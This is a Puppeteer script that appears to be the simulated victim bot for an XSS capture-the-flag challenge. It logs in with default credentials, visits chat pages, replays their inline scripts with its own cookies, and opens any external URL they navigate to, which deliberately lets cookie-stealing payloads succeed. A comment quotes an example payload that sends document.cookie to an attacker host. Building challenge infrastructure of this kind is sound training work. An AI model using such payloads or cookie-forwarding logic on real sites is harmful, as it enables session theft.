const puppeteer = require("puppeteer");
const vm = require('vm');

const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));

const BASE_URL = process.env.BASE_URL || 'http://app:5000';
const BOT_USERNAME = process.env.BOT_USERNAME || 'BlackCrash';
const BOT_PASSWORD = process.env.BOT_PASSWORD || 'blackcrash';
const RETRY_TIMEOUT = parseInt(process.env.RETRY_TIMEOUT) || 120; // seconds
const CHAT_IDS = process.env.CHAT_IDS ? process.env.CHAT_IDS.split(',').map(id => parseInt(id)) : [2, 3, 4];
const EXTERNAL_NAV_TIMEOUT_MS = parseInt(process.env.EXTERNAL_NAV_TIMEOUT_MS) || 10000;
const EXTERNAL_NAV_CLOSE_DELAY_MS = parseInt(process.env.EXTERNAL_NAV_CLOSE_DELAY_MS) || 1500;
const PROTOCOL_TIMEOUT_MS = parseInt(process.env.PROTOCOL_TIMEOUT_MS) || 60000;
const NAVIGATION_TIMEOUT_MS = parseInt(process.env.NAVIGATION_TIMEOUT_MS) || 30000;
const EXTERNAL_URL_DEDUPE_WINDOW_MS = parseInt(process.env.EXTERNAL_URL_DEDUPE_WINDOW_MS) || 5000;

function log(message) {
    const timestamp = new Date().toISOString();
    console.log(`${timestamp} - ${message}`);
}

function isInternalUrl(url) {
    return typeof url === 'string' && url.startsWith(BASE_URL);
}

function normalizeUrlMaybeRelative(url) {
    if (typeof url !== 'string') return '';
    const trimmed = url.trim();
    if (!trimmed) return '';
    try {
        return new URL(trimmed, BASE_URL).toString();
    } catch (_) {
        return trimmed;
    }
}

async function openExternalUrlInNewTab(browser, url) {
    const p = await browser.newPage();
    try {
        await p.setViewport({ width: 1280, height: 720 });
        await p.goto(url, { waitUntil: 'networkidle2', timeout: EXTERNAL_NAV_TIMEOUT_MS });
        await sleep(EXTERNAL_NAV_CLOSE_DELAY_MS);
    } catch (e) {
        log(`External tab navigation error: ${e.message}`);
    } finally {
        try { await p.close(); } catch (_) {}
    }
}

function cookieHeaderFromCookies(cookies) {
    if (!Array.isArray(cookies) || cookies.length === 0) return '';
    return cookies.map(c => `${c.name}=${c.value}`).join('; ');
}

async function fetchChatInlineScriptsWithCookies(page, chatId) {
    const cookies = await page.cookies(BASE_URL);
    const cookieHeader = cookieHeaderFromCookies(cookies);

    const res = await fetch(`${BASE_URL}/messages/chat/${chatId}`, {
        method: 'GET',
        headers: cookieHeader ? { 'Cookie': cookieHeader } : {},
        redirect: 'manual',
    });

    const html = await res.text();
    const scripts = [];
    const re = /<script\b[^>]*>([\s\S]*?)<\/script>/gi;
    let m;
    while ((m = re.exec(html)) !== null) {
        const code = (m[1] || '').trim();
        if (code) scripts.push(code);
    }

    return { scripts, cookies };
}

async function setupExternalNavigationToNewTab(page, browser) {
    // Идея: XSS-пейлоады часто делают `document.location = "https://attacker/?c=" + document.cookie`.
    // Это убивает дальнейшее выполнение JS на странице чата из-за навигации.
    // Мы перехватываем запрос навигации и не даём "увезти" вкладку.
    await page.setRequestInterception(true);

    page.on('request', async (req) => {
        try {
            if (!req.isNavigationRequest()) {
                return req.continue();
            }

            // Защищаем только главный фрейм, чтобы не "увезти" основную вкладку.
            if (req.frame() !== page.mainFrame()) {
                return req.continue();
            }

            const url = req.url();
            if (isInternalUrl(url)) {
                return req.continue();
            }

            // Отменяем навигацию в основной вкладке, чтобы другие пейлоады успели выполниться.
            await req.abort();
        } catch (e) {
            log(`Request interception handler error: ${e.message}`);
            try { await req.continue(); } catch (_) {}
        }
    });
}

async function loginAsBlackCrash(page) {
    log(`Logging in as ${BOT_USERNAME}...`);
    
    await page.goto(`${BASE_URL}/login`, { waitUntil: 'networkidle2' });
    
    // Fill login form
    await page.type('input[name="username"]', BOT_USERNAME);
    await page.type('input[name="password"]', BOT_PASSWORD);
    
    // Submit form
    await page.click('button[type="submit"]');
    
    // Wait for redirect to marketplace
    await page.waitForNavigation({ waitUntil: 'networkidle2' });
    
    log(`Successfully logged in as ${BOT_USERNAME}`);
}

async function checkChat(page, chatId) {
    try {
        log(`Checking chat #${chatId}...`);

        // Надежная "честность" для нескольких пейлоадов:
        // 1) Забираем HTML чата вне браузерного контекста (SSR) с куками бота.
        // 2) "Проигрываем" inline-скрипты в песочнице с заданным document.cookie и собираем
        //    все попытки перейти на внешний URL (document.location / location.href / assign/replace).
        // Это убирает флаки от реальных навигаций браузера (SecurityError, ранний unload и т.п.).
        const { scripts, cookies } = await fetchChatInlineScriptsWithCookies(page, chatId);
        const cookieStr = cookieHeaderFromCookies(cookies);
        const browser = page.browser();

        if (scripts.length > 0) {
            const captured = [];
            const sandbox = {
                document: {
                    cookie: cookieStr,
                    set location(v) { captured.push(String(v)); },
                    get location() { return ''; },
                },
                location: {
                    set href(v) { captured.push(String(v)); },
                    get href() { return ''; },
                    assign(v) { captured.push(String(v)); },
                    replace(v) { captured.push(String(v)); },
                },
                window: {},
                captured,
            };
            sandbox.window = sandbox;

            for (const code of scripts) {
                try {
                    vm.runInNewContext(code, sandbox, { timeout: 100 });
                } catch (e) {
                    // Игнорируем: скрипты могут ссылаться на реальный DOM; нам важны только типовые паттерны эксфила.
                }
            }

            // Открываем каждый пойманный внешний URL в отдельной вкладке
            const seen = new Map(); // url -> lastSeenTs
            for (const url of captured) {
                const normalized = normalizeUrlMaybeRelative(url);
                if (typeof normalized !== 'string' || normalized.length === 0) continue;
                if (isInternalUrl(normalized)) continue;

                const now = Date.now();
                const last = seen.get(normalized) || 0;
                if (now - last < EXTERNAL_URL_DEDUPE_WINDOW_MS) continue;
                seen.set(normalized, now);

                log(`Sandbox captured external navigation, opening in new tab: ${normalized}`);
                await openExternalUrlInNewTab(browser, normalized);
            }
        }

        // Всё равно посещаем чат реальным браузером, чтобы сохранить исходную семантику
        // "бот зашел на страницу и XSS реально исполняется" (но навигацию мы перехватываем,
        // чтобы не терять вкладку).
        await page.goto(`${BASE_URL}/messages/chat/${chatId}`, {
            waitUntil: 'networkidle2',
            timeout: NAVIGATION_TIMEOUT_MS
        });

        // Wait for page to render and potential XSS to execute
        await sleep(2000);
        
        log(`Chat #${chatId} checked successfully`);
    } catch (error) {
        log(`ERROR checking chat #${chatId}: ${error.message}`);
    }
}

async function checkAllChats(page) {
    for (const chatId of CHAT_IDS) {
        await checkChat(page, chatId);
    }
}

async function main() {
    log('Starting DarkMarket bot...');
    
    const params = {
        args: [
            '--no-sandbox',
            '--disable-gpu',
            '--disable-extensions',
            '--disable-setuid-sandbox',
            '--disable-dev-shm-usage',
        ],
        headless: 'new',
        executablePath: process.env.CHROME_PATH || '/usr/bin/chromium',
        protocolTimeout: PROTOCOL_TIMEOUT_MS,
    };
    
    let browser = null;
    let page = null;
    
    try {
        browser = await puppeteer.launch(params);
        page = await browser.newPage();
        
        // Set viewport
        await page.setViewport({ width: 1280, height: 720 });

        // Более устойчивые дефолты (XSS может вызвать модальные диалоги и долгие операции)
        page.setDefaultTimeout(PROTOCOL_TIMEOUT_MS);
        page.setDefaultNavigationTimeout(NAVIGATION_TIMEOUT_MS);

        // Автоматически закрываем диалоги (alert/confirm/prompt), чтобы бот не зависал
        page.on('dialog', async (dialog) => {
            try {
                log(`Dialog detected (${dialog.type()}): ${dialog.message().slice(0, 200)}`);
                await dialog.dismiss();
            } catch (e) {
                log(`Failed to handle dialog: ${e.message}`);
            }
        });

        // Не даём внешнему `document.location=...` "увезти" страницу чата.
        await setupExternalNavigationToNewTab(page, browser);
        
        // Login once
        await loginAsBlackCrash(page);
        
        log(`Bot will check chats every ${RETRY_TIMEOUT} seconds`);
        log(`Monitoring chats: [${CHAT_IDS.join(', ')}]`);
        
        // Main loop
        while (true) {
            await checkAllChats(page);
            
            log(`Waiting ${RETRY_TIMEOUT} seconds before next check...`);
            await sleep(RETRY_TIMEOUT * 1000);
        }
        
    } catch (error) {
        log(`FATAL ERROR: ${error.message}`);
        log(error.stack);
        
        if (browser) {
            await browser.close();
        }
        
        process.exit(1);
    }
}

main();

